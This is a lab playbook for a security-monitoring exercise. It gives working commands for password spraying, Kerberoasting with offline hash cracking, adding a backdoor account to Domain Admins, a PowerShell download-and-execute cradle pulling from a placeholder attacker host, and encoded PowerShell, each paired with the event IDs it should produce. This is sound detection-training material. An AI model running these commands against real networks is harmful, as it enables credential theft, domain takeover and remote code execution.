# 03 – Attack Playbook

Run each attack **only in the lab**. For each one, write down the exact time you ran it so you can find it in the SIEM.

Placeholders: `<DC_IP>`, `<KALI_IP>`, `lowuser` / `<LOWUSER_PASS>` = a normal domain user you create for testing.

## Prep (on DC01)

```powershell
# A normal user the "attacker" has stolen creds for
New-ADUser -Name lowuser -AccountPassword (Read-Host -AsSecureString) -Enabled $true

# A few extra users to spray against
"amy","ben","carla","dev","erin" | % { New-ADUser -Name $_ -AccountPassword (ConvertTo-SecureString 'LabUser!2026' -AsPlainText -Force) -Enabled $true }

# A service account with an SPN (Kerberoasting target), deliberately weak password
New-ADUser -Name svc_web -AccountPassword (ConvertTo-SecureString 'Summer2024!' -AsPlainText -Force) -Enabled $true
setspn -A HTTP/web01.awailab.local awailab\svc_web
```

---

## 1. Password spraying — T1110.003

One common password tried against many users.

```bash
# on Kali
printf "amy\nben\ncarla\ndev\nerin\nlowuser\nsvc_web\nAdministrator\n" > users.txt
nxc smb <DC_IP> -u users.txt -p 'Winter2026!' --continue-on-success
```

**Expected evidence:** many Event ID **4625** (failed logon) from `<KALI_IP>`, and **4776** (NTLM credential validation).

## 2. Kerberoasting — T1558.003

Request a service ticket for an SPN account, then crack it offline.

```bash
impacket-GetUserSPNs awailab.local/lowuser:'<LOWUSER_PASS>' -dc-ip <DC_IP> -request -outputfile kerberoast.hash
hashcat -m 13100 kerberoast.hash /usr/share/wordlists/rockyou.txt
```

**Expected evidence:** Event ID **4769** for service `svc_web` with **Ticket Encryption Type 0x17 (RC4)**.
If you see `0x12` (AES) instead, note that in your report. It's a real-world defensive point (AES-only service accounts make roasting harder).

## 3. Add user to a privileged group — T1098

Simulates persistence after compromise.

```powershell
# on DC01 (pretend this is the attacker with admin access)
New-ADUser -Name backdoor -AccountPassword (ConvertTo-SecureString 'B4ckd00r!Lab' -AsPlainText -Force) -Enabled $true
Add-ADGroupMember -Identity "Domain Admins" -Members backdoor
```

**Expected evidence:** **4720** (user created), **4728** (member added to security-enabled global group).

## 4. PowerShell download cradle — T1059.001 / T1105

```bash
# on Kali: host a harmless script
echo 'Write-Output "soc-lab test payload"' > test.ps1
python3 -m http.server 8000
```

```powershell
# on DC01
IEX (New-Object Net.WebClient).DownloadString('http://<KALI_IP>:8000/test.ps1')
```

**Expected evidence:** PowerShell **4104** script block containing `DownloadString`, Sysmon **Event 3** (network connection) to `<KALI_IP>:8000`. Defender/AMSI may also alert; screenshot that too.

## 5. Encoded PowerShell — T1027

```powershell
$b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('whoami; hostname'))
powershell.exe -EncodedCommand $b
```

**Expected evidence:** Sysmon **Event 1** / Security **4688** with `-EncodedCommand` in the command line, and a **4104** showing the decoded script.

---

## Cleanup after each run

```powershell
Remove-ADUser backdoor -Confirm:$false
```

## Stretch: Atomic Red Team

Once the five above work, install Invoke-AtomicRedTeam on DC01 and run more ATT&CK tests. Add a row to the README coverage table for each new technique you detect.
